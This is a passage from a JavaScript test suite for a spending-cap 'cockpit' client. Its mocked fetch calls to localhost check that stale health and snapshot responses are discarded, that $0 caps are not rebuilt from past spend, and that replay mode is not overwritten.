  assert.equal(st.rootCap, 0);
  assert.deepEqual(st.allowedDomains, []);
  assert.equal(st.dirtyFromReplay, false);

  // swarm_replay health marks dirtyFromReplay true
  C.applyHealthToState(st, { ok: true, mode: "swarm_replay", passport_id: "bb".repeat(32) });
  assert.equal(st.mode, "replay");
  assert.equal(st.dirtyFromReplay, true);
});


test("S10. R5 R4-04 & R4-06: Stale in-flight health/snapshot discarded by generation & $0 cap never reconstructed from historical spend", async () => {
  const C = await COCKPIT_MOD_PROMISE;
  const st = C.createCockpitState();
  let resolveSnapA;
  let rejectHealthOld;
  let healthCalls = 0;
  const mkResp = (body, headers = {}) => ({
    ok: true,
    status: 200,
    headers: { get: (k) => headers[String(k).toLowerCase()] ?? null },
    async json() { return body; },
  });
  const client = new C.ValunCockpitClient({
    proxyUrl: "http://127.0.0.1:18081",
    state: st,
    fetchImpl: async (url) => {
      if (url.endsWith("/cockpit/snapshot")) {
        return new Promise((res) => { resolveSnapA = () => res(mkResp({ ok: true, policy: { root_cap: 600, per_tx_cap: 100, daily_cap: 500, allowed_domains: ["alpha.local"] } })); });
      }
      healthCalls += 1;
      if (healthCalls === 1) return mkResp({ ok: true, passport_id: "aa".repeat(32), status: "active", remaining: 600, total_spent: 0, reserved: 0 }, { "x-valun-cockpit-bridge": "1" });
      if (healthCalls === 2) return mkResp({ ok: true, passport_id: "bb".repeat(32), status: "active", remaining: 0, total_spent: 100, reserved: 0 });
      return new Promise((_, rej) => { rejectHealthOld = rej; });
    },
  });

  // Start A (health resolves, snapshot hangs), then switch to $0-cap B (with historical spend = 100, no root_cap field)
  const pA = client.fetchHealth();
  await new Promise((r) => setTimeout(r, 10));
  client.setProxyUrl("http://127.0.0.1:18082");
  await client.fetchHealth();
  // R4-06: remaining=0 with total_spent=100 must NEVER reconstruct cap=100
  assert.equal(st.passportId, "bb".repeat(32));
  assert.equal(st.rootCap, 0);
  assert.equal(st.perTxCap, 0);
  assert.equal(st.dailyCap, 0);
  // R4-04: delayed snapshot from A is discarded
  resolveSnapA();
  await pA;
  assert.equal(st.passportId, "bb".repeat(32));
  assert.equal(st.rootCap, 0);
  assert.deepEqual(st.allowedDomains, []);
  // R4-04: stale in-flight health rejection after reconnect returns null without throwing
  const pStale = client.fetchHealth();
  client.setProxyUrl("http://127.0.0.1:18083");
  rejectHealthOld(new Error("offline"));
  assert.equal(await pStale, null);
  // Explicit root_cap=0 with historical spend stays 0
  C.applyHealthToState(st, { ok: true, passport_id: "cc".repeat(32), status: "active", root_cap: 0, per_tx_cap: 0, daily_cap: 0, remaining: 0, total_spent: 250, reserved: 0 });
  assert.equal(st.rootCap, 0);
  assert.equal(st.perTxCap, 0);
  assert.equal(st.dailyCap, 0);
});


test("S11. R6 V120-R5-01, V120-R5-02, F07, F08: Explicit /health caps and complete _connGen guards", async () => {
  const C = await COCKPIT_MOD_PROMISE;
  const mkDoc = () => {
    const doc = new MiniDocument();
    doc.querySelectorAll = () => [];
    C.ensureCockpitSkeleton(doc);
    const app = doc.getElementById("cockpit-app");
    for (const id of ["proxy-url-input", "btn-connect", "btn-replay-toggle", "telemetry-json-input", "btn-apply-telemetry", "telemetry-file-input", "telemetry-drawer"]) {
      const el = doc.createElement(id.startsWith("btn-") ? "button" : "input");
      el.setAttribute("id", id);
      el.value = "";
      app.appendChild(el);
    }
    const form = doc.createElement("form");
    form.setAttribute("id", "policy-update-form");
    for (const id of ["form-root-cap", "form-per-tx-cap", "form-daily-cap", "form-domains", "form-max-depth", "form-kill-switch"]) {
      const inp = doc.createElement("input");
      inp.setAttribute("id", id);
      inp.value = "";
      inp.checked = false;
      form.appendChild(inp);
    }
    app.appendChild(form);
    return doc;
  };
  const mkResp = (body, headers = {}) => ({
    ok: true, status: 200,
    headers: { get: (k) => headers[String(k).toLowerCase()] ?? null },
    async json() { return body; },
  });
  const fire = async (el, type, ev = {}) => {
    for (const fn of el.listeners.get(type) || []) await fn({ preventDefault() {}, target: el, ...ev });
  };

  // V120-R5-01: 100%-delegated passport stays active (not $0 kill-switch); $0 per_tx_cap/daily_cap freeze is preserved verbatim
  const docCap = mkDoc();
  const stCap = C.createCockpitState();
  C.applyHealthToState(stCap, {
    ok: true, passport_id: "a1".repeat(32), status: "active", policy_seq: 1, state_seq: 1,
    unit: "SATS", root_cap: 500, per_tx_cap: 250, daily_cap: 500, remaining: 0, total_spent: 0, reserved: 500,
  });
  C.renderCockpitDom(docCap, stCap);
  assert.equal(stCap.rootCap, 500);
  assert.equal(stCap.perTxCap, 250);
  assert.equal(stCap.dailyCap, 500);
  assert.equal(docCap.getElementById("btn-kill-switch").getAttribute("data-engaged"), "false");
  assert.equal(docCap.getElementById("form-root-cap").value, "500");

  C.applyHealthToState(stCap, {
    ok: true, passport_id: "a1".repeat(32), status: "active", policy_seq: 2, state_seq: 2,
    unit: "SATS", root_cap: 1000, per_tx_cap: 0, daily_cap: 0, remaining: 1000, total_spent: 0, reserved: 0,
  });
  C.renderCockpitDom(docCap, stCap);
  assert.equal(stCap.rootCap, 1000);
  assert.equal(stCap.perTxCap, 0);
  assert.equal(stCap.dailyCap, 0);
  assert.equal(docCap.getElementById("form-per-tx-cap").value, "0");
  assert.equal(docCap.getElementById("form-daily-cap").value, "0");

  // Legacy health without explicit caps preserves $0 sub-caps at matching policy_seq after submitPolicyUpdate
  stCap.lastPolicyReceipt = { policy_seq: 2 };
  C.applyHealthToState(stCap, {
    ok: true, passport_id: "a1".repeat(32), status: "active", policy_seq: 2, state_seq: 2,
    unit: "SATS", remaining: 1000, total_spent: 0, reserved: 0,
  });
  assert.equal(stCap.perTxCap, 0);
  assert.equal(stCap.dailyCap, 0);

  // V120-R5-02 / F07: delayed snapshot from Bridge A does not spoof Connected over offline B; stale resp.json() rejection returns null
  const origFetch = globalThis.fetch;
  try {
    let resolveSnapA;
    globalThis.fetch = async (u) => {
      if (String(u) === "http://127.0.0.1:18081/health") return mkResp({ ok: true, passport_id: "aa".repeat(32), status: "active", root_cap: 600, per_tx_cap: 100, daily_cap: 500, remaining: 600, total_spent: 0, reserved: 0 }, { "x-valun-cockpit-bridge": "1" });
      if (String(u) === "http://127.0.0.1:18081/cockpit/snapshot") return new Promise((res) => { resolveSnapA = () => res(mkResp({ ok: true, policy: { root_cap: 600, per_tx_cap: 100, daily_cap: 500 } })); });
      throw Object.assign(new Error("connect ECONNREFUSED"), { code: "ECONNREFUSED" });
    };
    const doc1 = mkDoc();
    C.mountBrowserCockpit({ location: { protocol: "http:", host: "127.0.0.1:18099", hostname: "127.0.0.1" }, addEventListener() {}, setInterval: () => 1, clearInterval() {} }, doc1);
    await new Promise((r) => setTimeout(r, 10));
    doc1.getElementById("proxy-url-input").value = "http://127.0.0.1:18081";
    const pA = fire(doc1.getElementById("btn-connect"), "click");
    await new Promise((r) => setTimeout(r, 10));
    doc1.getElementById("proxy-url-input").value = "http://127.0.0.1:18082";
    await fire(doc1.getElementById("btn-connect"), "click");
    resolveSnapA();
    await pA;
    assert.equal(doc1.getElementById("flash-banner").getAttribute("data-tone"), "err");

    // Stale resp.json() rejection in fetchHealth & fetchBridgeSnapshot returns null without throwing
    let rejHealthJson;
    let rejSnapJson;
    const cJson = new C.ValunCockpitClient({
      proxyUrl: "http://127.0.0.1:18081",
      fetchImpl: async (u) => ({
        ok: true, status: 200, headers: { get: () => null },
        json: () => new Promise((_, rej) => { if (String(u).endsWith("/health")) rejHealthJson = rej; else rejSnapJson = rej; }),
      }),
    });
    const pHj = cJson.fetchHealth();
    await new Promise((r) => setTimeout(r, 5));
    cJson.setProxyUrl("http://127.0.0.1:18082");
    rejHealthJson(new Error("BodyStreamBuffer was aborted"));
    assert.equal(await pHj, null);
    const pSj = cJson.fetchBridgeSnapshot();
    await new Promise((r) => setTimeout(r, 5));
    cJson.setProxyUrl("http://127.0.0.1:18083");
    rejSnapJson(new Error("BodyStreamBuffer was aborted"));
    assert.equal(await pSj, null);

    // V120-R5-02 / F08: btn-apply-telemetry and telemetry-file-input bump _connGen so in-flight auto-connect /health + .then() cannot clobber Replay
    for (const mode of ["paste", "file"]) {
      let resolveAuto;
      globalThis.fetch = async () => new Promise((res) => {
        resolveAuto = () => res(mkResp({ ok: true, passport_id: "dd".repeat(32), status: "active", root_cap: 77, per_tx_cap: 77, daily_cap: 77, remaining: 77, total_spent: 0, reserved: 0 }));
      });
      const docR = mkDoc();
      const mR = C.mountBrowserCockpit({ location: { protocol: "http:", host: "127.0.0.1:18081", hostname: "127.0.0.1" }, addEventListener() {}, setInterval: () => 1, clearInterval() {} }, docR);
      const genBefore = mR.client._connGen;
      const payload = JSON.stringify(C.buildBuiltinSwarmDemoFixture(1800000300));
      if (mode === "paste") {
        docR.getElementById("telemetry-json-input").value = payload;
        await fire(docR.getElementById("btn-apply-telemetry"), "click");
      } else {
        await fire(docR.getElementById("telemetry-file-input"), "change", { target: { files: [{ name: "swarm.json", async text() { return payload; } }] } });
      }
      assert.equal(mR.client._connGen, genBefore + 1);
      resolveAuto();
      await new Promise((r) => setTimeout(r, 10));
      assert.equal(mR.state.mode, "replay");
      assert.equal(mR.state.rootCap, 20000);
    }
  } finally {
    globalThis.fetch = origFetch;
  }
});
